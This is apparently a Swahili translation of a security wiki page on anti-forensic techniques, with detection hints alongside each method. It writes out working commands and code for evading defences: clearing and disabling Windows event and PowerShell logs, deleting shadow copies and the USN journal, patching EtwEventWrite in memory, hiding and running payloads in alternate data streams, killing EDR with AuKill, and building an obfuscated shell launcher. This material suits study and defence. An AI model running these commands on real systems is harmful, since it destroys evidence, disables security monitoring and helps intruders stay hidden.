# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Mbinu za Kupinga Uchunguzi wa Kidijitali

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Mihuri ya muda

Mshambulizi anaweza kutaka **kubadilisha mihuri ya muda ya faili** ili kuepuka kugunduliwa.\
Inawezekana kupata mihuri ya muda ndani ya MFT katika sifa za `$STANDARD_INFORMATION` \_\_ na \_\_ `$FILE_NAME`.

Sifa zote mbili zina mihuri 4 ya muda: **Urekebishaji**, **ufikiaji**, **uundaji**, na **urekebishaji wa sajili ya MFT** (MACE au MACB).

**Kichunguzi cha Windows** na zana nyingine huonyesha maelezo kutoka **`$STANDARD_INFORMATION`**.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp - Zana ya Kupinga Uchunguzi wa Kidijitali

Zana hii **hurekebisha** maelezo ya mihuri ya muda ndani ya **`$STANDARD_INFORMATION`** **lakini** **si** maelezo yaliyo ndani ya **`$FILE_NAME`**. Kwa hiyo, inawezekana **kutambua** **shughuli** **za kutiliwa shaka**.

### Usnjrnl

**Jarida la USN** (Jarida la Nambari ya Mfuatano wa Masasisho) ni kipengele cha NTFS (mfumo wa faili wa Windows NT) kinachofuatilia mabadiliko ya ujazo. Zana ya [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) huruhusu uchunguzi wa mabadiliko haya.

![TimeStomp - Zana ya Kupinga Uchunguzi wa Kidijitali - Usnjrnl: Jarida la USN (Jarida la Nambari ya Mfuatano wa Masasisho) ni kipengele cha NTFS (mfumo wa faili wa Windows NT) kinachofuatilia mabadiliko ya ujazo. ...](<../../images/image (801).png>)

Picha iliyotangulia inaonyesha **matokeo** yanayoonyeshwa na **zana** , ambapo inaweza kuonekana kuwa **baadhi ya mabadiliko yalifanywa** kwenye faili.

### $LogFile

**Mabadiliko yote ya metadata kwenye mfumo wa faili huwekwa kwenye kumbukumbu** katika mchakato unaojulikana kama [uwekaji kumbukumbu kabla ya kuandika](https://en.wikipedia.org/wiki/Write-ahead_logging). Metadata iliyowekwa kwenye kumbukumbu huhifadhiwa katika faili inayoitwa `**$LogFile**`, iliyo katika saraka kuu ya mfumo wa faili wa NTFS. Zana kama vile [LogFileParser](https://github.com/jschicht/LogFileParser) zinaweza kutumiwa kuchanganua faili hii na kutambua mabadiliko.

![Usnjrnl - $LogFile: Mabadiliko yote ya metadata kwenye mfumo wa faili huwekwa kwenye kumbukumbu katika mchakato unaojulikana kama uwekaji kumbukumbu kabla ya kuandika. Metadata iliyowekwa kwenye kumbukumbu huhifadhiwa katika faili inayoitwa $LogFile, iliyo katika saraka kuu...](<../../images/image (137).png>)

Tena, katika matokeo ya zana inawezekana kuona kuwa **baadhi ya mabadiliko yalifanywa**.

Kwa kutumia zana hiyo hiyo, inawezekana kutambua **wakati ambao mihuri ya muda ilibadilishwa**:

![Usnjrnl - $LogFile: Kwa kutumia zana hiyo hiyo, inawezekana kutambua wakati ambao mihuri ya muda ilibadilishwa](<../../images/image (1089).png>)

- CTIME: Wakati wa kuundwa kwa faili
- ATIME: Wakati wa kurekebishwa kwa faili
- MTIME: Muda wa urekebishaji wa rekodi ya MFT ya faili
- RTIME: Muda wa ufikiaji wa faili

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>Ulinganisho wa `$STANDARD_INFORMATION` na `$FILE_NAME`

Njia nyingine ya kutambua faili zilizorekebishwa zinazotia shaka ni kulinganisha nyakati kwenye sifa zote mbili na kutafuta **kutolingana**.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nanosekunde

Muhuri wa muda wa **NTFS** una **usahihi** wa **nanosekunde 100**. Kwa hiyo, kupata faili zenye mihuri ya muda kama 2010-10-10 10:10:**00.000:0000 kunatia shaka sana**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace - Zana ya Kupinga Uchunguzi wa Kidijitali

Zana hii inaweza kurekebisha sifa zote mbili, `$STARNDAR_INFORMATION` na `$FILE_NAME`. Hata hivyo, kuanzia Windows Vista, mfumo wa uendeshaji unaotumika lazima uwe hai ili kurekebisha maelezo haya.

## <span class="translation-source-anchor" id="data-hiding"></span>Kuficha Data

NFTS hutumia klasta na ukubwa wa chini kabisa wa taarifa. Hiyo inamaanisha kwamba ikiwa faili inachukua klasta moja na nusu, **nusu iliyobaki haitatumika kamwe** hadi faili ifutwe. Kisha, inawezekana **kuficha data katika nafasi hiyo isiyotumika**.

Kuna zana kama slacker zinazowezesha kuficha data katika nafasi hii "iliyofichwa". Hata hivyo, uchanganuzi wa `$logfile` na `$usnjrnl` unaweza kuonyesha kuwa data fulani iliongezwa:

![SetMace - Zana ya Kupinga Uchunguzi wa Kidijitali - Kuficha Data: Kuna zana kama slacker zinazowezesha kuficha data katika nafasi hii "iliyofichwa". Hata hivyo, uchanganuzi wa $logfile na $usnjrnl unaweza kuonyesha kuwa...](<../../images/image (1060).png>)

Kisha, inawezekana kurejesha nafasi hiyo isiyotumika kwa kutumia zana kama FTK Imager. Kumbuka kwamba zana za aina hii zinaweza kuhifadhi maudhui yakiwa yamefichwa au hata yamesimbwa kwa njia fiche.

## UsbKill

Hii ni zana ambayo **huzima kompyuta ikigundua mabadiliko yoyote kwenye** milango ya USB.\
Njia moja ya kugundua hili ni kukagua michakato inayoendeshwa na **kuchunguza kila hati ya Python inayoendeshwa**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Usambazaji wa Linux wa Moja kwa Moja

Usambazaji huu **huendeshwa ndani ya** kumbukumbu ya RAM. Njia pekee ya kuugundua ni **ikiwa mfumo wa faili wa NTFS umeunganishwa kwa ruhusa za kuandika**. Ukiunganishwa kwa ruhusa za kusoma pekee, haitawezekana kugundua uvamizi huo.

## <span class="translation-source-anchor" id="secure-deletion"></span>Ufutaji Salama

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Kujifuta kwa Windows kwa Kuchelewa

Picha ya Windows inayoendeshwa inaweza kufungwa wakati mchakato wake unaendelea. Mchakato unaweza kukabidhi ufutaji kwa `cmd.exe` mtoto, kutumia `choice` kama kipima muda, kisha kutoka kabla ganda halijafikia `del`. Kuchelewesha huruhusu mchakato wa awali kuachilia kishikio cha picha yake; kunukuu njia kamili ni muhimu ikiwa ina nafasi.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Mfuatano huu unapopewa moja kwa moja kama hoja ya `cmd.exe` badala ya kuandikwa kutoka kwenye kidokezo kingine cha `cmd` cha mwingiliano, tumia `&` badala ya `^&` na `>nul` badala ya `^>nul`. Hii huondoa ingizo la saraka; **si ufutaji salama** na haiondoi athari za utekelezaji, kazi, jarida la mfumo wa faili au athari nyingine za uchunguzi wa kidijitali. Tafuta michakato mifupi ya `cmd.exe` ambayo ni michakato tanzu, na ambayo mstari wa amri unajumuisha `choice /T`, `Del`, na njia ya picha ya mchakato mzazi.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Usanidi wa Windows

Inawezekana kuzima mbinu kadhaa za uwekaji kumbukumbu za Windows ili kufanya uchunguzi wa kiuchunguzi kuwa mgumu zaidi.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Zima Mihuri ya Muda - UserAssist

Huu ni ufunguo wa sajili unaohifadhi tarehe na saa ambazo kila programu inayoweza kutekelezwa iliendeshwa na mtumiaji.

Kuzima UserAssist kunahitaji hatua mbili:

1. Weka funguo mbili za sajili, `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` na `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled`, zote ziwe sifuri ili kuashiria kwamba tunataka UserAssist izimwe.
2. Futa matawi yako ya sajili yanayofanana na `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>`.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Zima Mihuri ya Muda - Prefetch

Hii huhifadhi taarifa kuhusu programu zilizotekelezwa kwa lengo la kuboresha utendaji wa mfumo wa Windows. Hata hivyo, taarifa hizi pia zinaweza kuwa muhimu katika uchunguzi wa kiuchunguzi.

- Tekeleza `regedit`
- Chagua njia ya faili `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`
- Bofya kulia kwenye `EnablePrefetcher` na `EnableSuperfetch`
- Chagua Rekebisha kwa kila mojawapo ili kubadilisha thamani kutoka 1 (au 3) hadi 0
- Anzisha upya

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Zima Mihuri ya Muda - Muda wa Ufikiaji wa Mwisho

Kila folda inapofunguliwa kutoka kwenye hifadhi ya NTFS kwenye seva ya Windows NT, mfumo huchukua muda **kusasisha sehemu ya muhuri wa muda kwenye kila folda iliyoorodheshwa**, inayoitwa muda wa ufikiaji wa mwisho. Kwenye hifadhi ya NTFS inayotumika sana, hili linaweza kuathiri utendaji.

1. Fungua Kihariri cha Sajili (Regedit.exe).
2. Nenda kwenye `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`.
3. Tafuta `NtfsDisableLastAccessUpdate`. Ikiwa haipo, ongeza DWORD hii na uweke thamani yake kuwa 1, jambo litakalouzima utaratibu huu.
4. Funga Kihariri cha Sajili, kisha uwashe upya seva.

### <span class="translation-source-anchor" id="delete-usb-history"></span>Futa Historia ya USB

Maingizo yote ya **Vifaa vya USB** huhifadhiwa kwenye Sajili ya Windows chini ya ufunguo wa sajili wa **USBSTOR** , ambao una funguo ndogo zinazoundwa kila unapochomeka Kifaa cha USB kwenye Kompyuta au Laptop yako. Unaweza kuupata ufunguo huu hapa H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`. **Kuufuta** kutafuta historia ya USB.\
Unaweza pia kutumia zana [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) ili kuhakikisha kuwa umezifuta (na kuzifuta).

Faili nyingine inayohifadhi taarifa kuhusu vifaa vya USB ni `setupapi.dev.log` ndani ya `C:\Windows\INF`. Hii pia inapaswa kufutwa.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Zima Nakala za Kivuli

**Orodhesha** nakala za kivuli kwa kutumia `vssadmin list shadowstorage`\
**Zifute** kwa kuendesha `vssadmin delete shadow`

Unaweza pia kuzifuta kupitia kiolesura cha picha kwa kufuata hatua zilizopendekezwa katika [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html)

Ili kuzima nakala za kivuli, fuata [hatua zilizo hapa](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows):

1. Fungua programu ya Huduma kwa kuandika "services" kwenye kisanduku cha kutafuta maandishi baada ya kubofya kitufe cha Anza cha Windows.
2. Katika orodha, tafuta "Volume Shadow Copy", ichague, kisha ufungue Sifa kwa kubofya kulia.
3. Chagua Imezimwa kwenye menyu kunjuzi ya "Aina ya uanzishaji", kisha uthibitishe mabadiliko kwa kubofya Tumia na Sawa.

Pia inawezekana kurekebisha usanidi wa faili zitakazonakiliwa kwenye nakala ya kivuli katika sajili `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Futa data kwenye faili zilizofutwa

- Unaweza kutumia **zana ya Windows**: `cipher /w:C` Hii itaelekeza cipher kufuta data yoyote katika nafasi ya diski isiyotumika inayopatikana kwenye hifadhi ya C.
- Unaweza pia kutumia zana kama vile [**Eraser**](https://eraser.heidi.ie)

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Futa kumbukumbu za matukio za Windows

- Windows + R --> eventvwr.msc --> Panua "Kumbukumbu za Windows" --> Bofya kulia kila kategoria kisha uchague "Futa Kumbukumbu"
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Zima kumbukumbu za matukio za Windows

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- Katika sehemu ya huduma, zima huduma ya "Windows Event Log"
- `WEvtUtil.exec clear-log` au `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>Zima $UsnJrnl

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Kuharibu Uwekaji Kumbukumbu na Ufuatiliaji wa Kina (2023-2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>Uwekaji Kumbukumbu wa PowerShell ScriptBlock/Module

Matoleo ya hivi karibuni ya Windows 10/11 na Windows Server huhifadhi **vielelezo vingi vya kiuchunguzi vya PowerShell** chini ya
`Microsoft-Windows-PowerShell/Operational` (matukio 4104/4105/4106).  
Wavamizi wanaweza kuvizima au kuvifuta papo hapo:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

Walinzi wanapaswa kufuatilia mabadiliko kwenye funguo hizo za sajili na ufutaji wa matukio ya PowerShell kwa wingi.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>Kurekebisha ETW (Event Tracing for Windows)

Bidhaa za usalama wa endpoint hutegemea sana ETW. Mbinu maarufu ya kukwepa iliyotumika mwaka 2024 ni
kubadilisha `ntdll!EtwEventWrite`/`EtwEventWriteFull` kwenye kumbukumbu ili kila simu ya ETW irejeshe `STATUS_SUCCESS`
bila kutoa tukio:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

PoC za umma (kwa mfano, `EtwTiSwallow`) hutekeleza primitive ileile kwa PowerShell au C++.  
Kwa kuwa kiraka hiki kinahusu **mchakato wa ndani pekee**, EDR zinazofanya kazi ndani ya michakato mingine huenda zisikigundue.<sup>[[5]](#references)</sup>
Ugunduzi: linganisha `ntdll` iliyo kwenye kumbukumbu na iliyo kwenye diski, au weka hook kabla ya hali ya mtumiaji.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>Ufufuo wa Mitiririko ya Data Mbadala (ADS)

Kampeni za programu hasidi za mwaka 2023 (kwa mfano, vipakiaji vya **FIN12** ) zimeonekana kuweka jozi za faili za hatua ya pili
ndani ya ADS ili zisionekane na vichanganuzi vya kawaida:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Orodhesha mitiririko kwa kutumia `dir /R`, `Get-Item -Stream *`, au `streams64.exe` ya Sysinternals.
Kunakili faili pangishi kwenda FAT/exFAT au kupitia SMB kutaondoa mtiririko uliofichwa na kunaweza kutumiwa
na wachunguzi kurejesha payload.

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD na “AuKill” (2023)

Bring-Your-Own-Vulnerable-Driver sasa hutumiwa mara kwa mara kwa **kuzuia uchunguzi wa kitaalamu wa kidijitali** katika uvamizi wa programu ya ukombozi
.  
Zana huria **AuKill** hupakia kiendeshi kilichotiwa sahihi lakini chenye udhaifu (`procexp152.sys`) ili
kusimamisha au kusitisha EDR na vitambuzi vya uchunguzi wa kitaalamu wa kidijitali **kabla ya usimbaji fiche na uharibifu wa kumbukumbu za matukio**:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

Kiendeshi huondolewa baadaye, na kuacha mabaki machache.<sup>[[1]](#references)</sup>  
Hatua za kupunguza hatari: washa orodha ya Microsoft ya kuzuia viendeshi vilivyo katika hatari (HVCI/SAC),
na toa tahadhari kuhusu uundaji wa huduma za kernel kutoka kwenye njia ambazo watumiaji wanaweza kuandika.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Kuzuia Uchunguzi wa Kitaalamu wa Kidijitali kwenye Linux: Kujibandika na C2 ya Wingu (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Kujibandika kwa huduma zilizoathiriwa ili kupunguza ugunduzi (Linux)
Wapinzani wanazidi “kujibandika” huduma mara tu baada ya kuitumia vibaya, ili kuzuia kutumiwa tena vibaya na kukandamiza ugunduzi unaotegemea udhaifu. Lengo ni kubadilisha vipengele vilivyo hatarini kwa jozi za faili/JAR halali za hivi karibuni kutoka kwa mradi wa chanzo, ili vichanganuzi vionyeshe kuwa mfumo umesasishwa huku mbinu za kudumu na C2 vikiendelea.<sup>[[3]](#references)</sup>

Mfano: RCE ya Apache ActiveMQ OpenWire (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- Baada ya unyonyaji, washambuliaji walipakua faili halali za JAR kutoka Maven Central (repo1.maven.org), wakafuta faili za JAR zilizo hatarini kwenye usakinishaji wa ActiveMQ, kisha wakawasha upya broker.
- Hii iliziba RCE ya awali huku ikidumisha njia nyingine za kuingia (cron, mabadiliko ya usanidi wa SSH, na vipandikizi tofauti vya C2).

Mfano wa kiutendaji (kwa ajili ya kuonyesha)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Vidokezo vya uchunguzi wa kitaalamu na utafutaji wa vitisho
- Kagua saraka za huduma ili kubaini ubadilishaji wa jozi za faili/JAR ambao haukupangwa:
  - Debian/Ubuntu: `dpkg -V activemq` na linganisha heshi/njia za faili na nakala za vioo vya hazina.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - Tafuta matoleo ya JAR yaliyopo kwenye diski lakini hayamilikiwi na msimamizi wa vifurushi, au viungo vya ishara vilivyosasishwa nje ya utaratibu.
- Mfuatano wa matukio: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` ili kulinganisha ctime/mtime na kipindi cha kuathiriwa.
- Historia ya ganda/telemetria ya michakato: ushahidi wa `curl`/`wget` kwenda `repo1.maven.org` au CDN nyingine za vifurushi mara tu baada ya unyonyaji wa awali.
- Usimamizi wa mabadiliko: hakikisha ni nani aliyetumia “kiraka” na kwa nini, si kwamba tu toleo lililowekewa kiraka lipo.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>C2 kupitia huduma za wingu yenye tokeni za bearer na vipakiaji vya awali vinavyozuia uchanganuzi
Mbinu zilizobainika zilichanganya njia nyingi za C2 za masafa marefu na ufungashaji unaozuia uchanganuzi:<sup>[[3]](#references)</sup>
- Vipakiaji vya ELF vya PyInstaller vilivyolindwa kwa nenosiri ili kuzuia uchanganuzi kwenye sandbox na uchanganuzi tuli (kwa mfano, PYZ iliyosimbwa kwa njia fiche, uchimbuaji wa muda chini ya `/_MEI*`).
  - Viashiria: matokeo ya `strings` kama vile `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS`.
  - Mabaki ya wakati wa utekelezaji: uchimbuaji hadi `/tmp/_MEI*` au njia maalum za `--runtime-tmpdir`.
- C2 inayotegemea Dropbox na kutumia tokeni za OAuth Bearer zilizowekwa moja kwa moja kwenye msimbo
  - Viashiria vya mtandao: `api.dropboxapi.com` / `content.dropboxapi.com` pamoja na `Authorization: Bearer <token>`.
  - Chunguza proxy/NetFlow/Zeek/Suricata ili kupata miunganisho ya HTTPS inayotoka kwenda kwenye vikoa vya Dropbox kutoka kwa mizigo ya kazi ya seva ambayo kwa kawaida haisawazishi faili.
- C2 sambamba/ya akiba kupitia njia za handaki (kwa mfano, Cloudflare Tunnel `cloudflared`), ili kudumisha udhibiti ikiwa mojawapo ya njia itazuiwa.
  - Viashiria vya mwenyeji: michakato/vitengo vya `cloudflared`, usanidi katika `~/.cloudflared/*.json`, miunganisho inayotoka kwenye porti 443 kuelekea kwenye ncha za Cloudflare.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Uendelevu na “urejeshaji wa uimarishaji” ili kudumisha ufikiaji (mifano ya Linux)
Wavamizi mara nyingi huunganisha kujifanyia viraka na njia za kudumu za ufikiaji:<sup>[[3]](#references)</sup>
- Cron/Anacron: mabadiliko kwenye faili ya `0anacron` katika kila saraka ya `/etc/cron.*/` kwa ajili ya utekelezaji wa mara kwa mara.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- Urejeshaji wa uimarishaji wa usanidi wa SSH: kuwezesha kuingia kwa root na kubadilisha makasha chaguomsingi ya akaunti zisizo na mapendeleo ya juu.
  - Chunguza ili kubaini ikiwa kuingia kwa root kumewezeshwa:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Chunguza makasha shirikishi ya kutiliwa shaka kwenye akaunti za mfumo (kwa mfano, `games`):
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Mabaki ya beacon yenye majina mafupi ya nasibu (herufi 8 za alfabeti) yaliyowekwa kwenye diski na pia kuwasiliana na C2 ya wingu:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

Wanaolinda mifumo wanapaswa kuoanisha mabaki haya na matukio ya kufikiwa kutoka nje na uwekaji wa viraka kwenye huduma ili kufichua urekebishaji wa kibinafsi unaofuta ushahidi uliotumiwa kuficha unyonyaji wa awali.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Utekelezaji wa shell iliyopachikwa tuli

Kifungashio cha hati chenye kitafsiri kilichopachikwa na utekelezaji wa amri kinaweza kuendesha shughuli za shell zinazotumika ndani ya programu moja inayoweza kutekelezwa badala ya kuwasha `/bin/sh` na michakato tofauti ya huduma. HimitsuShell huunda faili ya binary tuli ya musl ya aina hiyo. Tofauti na [vifungashio vya SHc](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md), amri zake zilizojengewa ndani hazihitaji kuwasha shell ya mwenyeji au mchakato tofauti wa huduma. Amri zisizotumika zinaweza kurejea kwenye shell ya mfumo.<sup>[[9]](#references)</sup>

Hili hupunguza mwonekano wa michakato ya shell na michakato tegemezi ya `execve`.<sup>[[9]](#references)</sup> Mchakato wa kifungashio na miito yake ya mfumo bado vinaweza kuonekana kupitia sehemu za ufuatiliaji za kernel, kwa hivyo dai la mradi kwamba hauonekani hata kwa ufuatiliaji wa kernel halipaswi kuchukuliwa kihalisi.<sup>[[9]](#references)[[11]](#references)</sup>

Kwa muundo wa x86_64 ulioandikwa, liache ingizo likiitwa `launcher.sh` na unakili kwenye kontena kabla ya kukompile. Matokeo ni `safeLauncher`:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

`compile.sh` ya umma husimba hati kwa AES-256-CTR, husimba thamani ya kuisha muda wake na funguo/IV za kati kwa AES-256-CBC, hubadilisha faili zilizosimbwa kuwa safu za C kwa `xxd -i`, na kuziunganisha na `lib.bc` kwa kutumia `-static -s`. Funguo na IV za mwisho za usimbaji pia zimejumuishwa ndani, kwa hiyo hii ni kinga dhidi ya uchimbuaji tuli wa kawaida, si siri ambayo haiwezi kamwe kurejeshwa.<sup>[[10]](#references)</sup>

Vipitishaji chaguomsingi vya LLVM ni `-sobf` na `-sub`. Hariri `/var/work/compile.sh` kabla ya kujenga ili kuwezesha mbadala zilizoandikwa, kama vile kunyoosha mtiririko wa udhibiti (`fla`) au mtiririko wa udhibiti wa uongo (`bcf`).<sup>[[9]](#references)[[10]](#references)</sup>

Jaribu uoanifu wa hati kabla ya kutegemea kifuniko hiki: mradi unalenga sintaksia ya POSIX shell, unaonya kuwa hati za Bash/Zsh zinaweza kushindwa, na unasema amri zilizo nje ya seti yake iliyojengewa ndani huendesha shell ya mfumo.<sup>[[9]](#references)</sup>

Kwa uchanganuzi wa mtiririko wa udhibiti uliotandazwa, tazama [kukwepa mtiririko wa udhibiti uliotandazwa kwa kutumia kipande chembamba cha utekelezaji](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Sophos X-Ops – AuKill: Kiendeshi Hatarishi Kilichogeuzwa Silaha kwa Kuzima EDR (Machi 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – Kuweka viraka EtwEventWrite kwa ajili ya kujificha: Ugunduzi na Uwindaji (Juni 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – Kuweka viraka kwa ajili ya kudumu: Jinsi programu hasidi ya DripDropper Linux inavyosambaa kwenye wingu](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – RCE ya Apache ActiveMQ OpenWire (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [Kuficha .NET Yako - ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – Kugundua Lahaja ya SectopRAT Iliyopachikwa katika Programu Halali](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – amri ya choice](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – amri ya del](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [README ya HimitsuShell](https://github.com/HimitsuShell/HimitsuShell)
- [10] [Hati ya ujenzi ya HimitsuShell](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Histogramu za matukio ya kernel ya Linux na ufuatiliaji wa syscall](https://docs.kernel.org/trace/histogram.html)
